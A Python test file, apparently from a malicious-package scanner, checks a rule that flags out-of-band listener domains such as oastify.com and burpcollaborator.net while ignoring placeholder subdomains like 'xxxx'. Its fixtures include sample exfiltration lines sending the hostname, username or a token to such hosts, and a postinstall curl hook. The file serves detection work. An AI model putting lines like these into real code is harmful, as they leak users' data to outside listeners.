"""Policy v45: a blank where the session id goes is nobody's listener.

The OAST listener rule (v42) had one open risk: a security tool carrying these domains in
a payload list. Such a tool prints instructions for a human tester --
    2. Copy your interaction URL (e.g. xxxx.oast.pro)
    ...
    PAYLOADS (paste as webhook URL):
       http://xxxx.oast.pro/baseline    <- confirm server makes request
-- and the rule must not confirm the package on those lines. The subdomain of a real
listener is the session id its client was handed; `xxxx` is a blank, and a blank belongs
to nobody.

Only the blank is cleared. A bare `interact.sh` with no subdomain keeps confirming, which
is what `dns.lookup(`${token}.interact.sh`)` leaves behind.
"""

from __future__ import annotations

import pytest
from hyena_contracts import Evidence, SignalEnvelope, SignalSeverity, VerdictLabel
from hyena_llm.semantic import apply_verified_adjudication_with_records

from tests.llm.test_local import make_input
from tests.llm.test_observed_chains import _raw_verdict

RULE = "OAST_LISTENER_DOMAIN_LITERAL"


# The version pin moves to the newest policy file on each bump; it now lives in
# `test_pypi_hook_chain_v46.py`. The rule tests below still hold under later versions --
# that is what makes them worth keeping after the bump.


def _rules(excerpt: str) -> list[str]:
    value, _ = make_input()
    value.sast_signals.signals.append(
        SignalEnvelope(
            artifact_id=value.artifact.artifact_id,
            run_id=value.sast_signals.run_id,
            producer=value.sast_signals.producer,
            signal_type="webhook-bin",
            severity=SignalSeverity.CRITICAL,
            confidence=0.9,
            payload_schema="fixture/sast/v1",
            payload={},
            evidence=[Evidence(kind="source", location="tool.py", line_start=7, excerpt=excerpt)],
        )
    )
    _, records = apply_verified_adjudication_with_records(
        value, _raw_verdict(value, VerdictLabel.SUSPICIOUS, [])
    )
    return [record.rule_id for record in records]


@pytest.mark.parametrize(
    "excerpt",
    [
        "   http://xxxx.oast.pro/baseline                     <- confirm server makes request",
        "  2. Copy your interaction URL (e.g. xxxx.oast.pro)",
        "Set webhook to: https://xxxx.oast.pro/redirect",
        "https://yyyy.interact.sh/",
        "https://example.oastify.com/",
        "https://your-subdomain.burpcollaborator.net/",
        "https://changeme.oast.fun/",
    ],
)
def test_a_blank_in_the_session_slot_does_not_confirm(excerpt: str) -> None:
    assert RULE not in _rules(excerpt)


@pytest.mark.parametrize(
    "excerpt",
    [
        # Shapes that v42 confirmed and that stay confirmed.
        "var collab = 'https://a1b2c3d4e5f6g7h8i9j0k1l2m3n4o5.oastify.com';",
        "fetch('https://b2c3d4e5f6g7h8i9j0k1l2m3n4o5p6q7.oast.fun/' + os.hostname())",
        "requests.get('http://x9z.burpcollaborator.net/' + getpass.getuser())",
        # No subdomain at all: the id is built at runtime, so there is no blank to read.
        "dns.lookup(`${token}.interact.sh`)",
        '"postinstall": "curl https://c3d4e5f6g7h8i9j0k1l2m3n4o5p6q7r8.oastify.com"',
    ],
)
def test_a_real_session_id_still_confirms(excerpt: str) -> None:
    assert RULE in _rules(excerpt)


def test_a_blank_is_one_repeated_letter_not_any_short_name() -> None:
    """`x9z.burpcollaborator.net` is short and still a real id. Digits and mixed letters
    are not blanks; only a single letter repeated is.
    """

    assert RULE in _rules("http://x9z.burpcollaborator.net/")
    assert RULE in _rules("http://abc.oast.pro/")
    assert RULE in _rules("http://1111.oast.pro/")
    assert RULE not in _rules("http://xxx.oast.pro/")
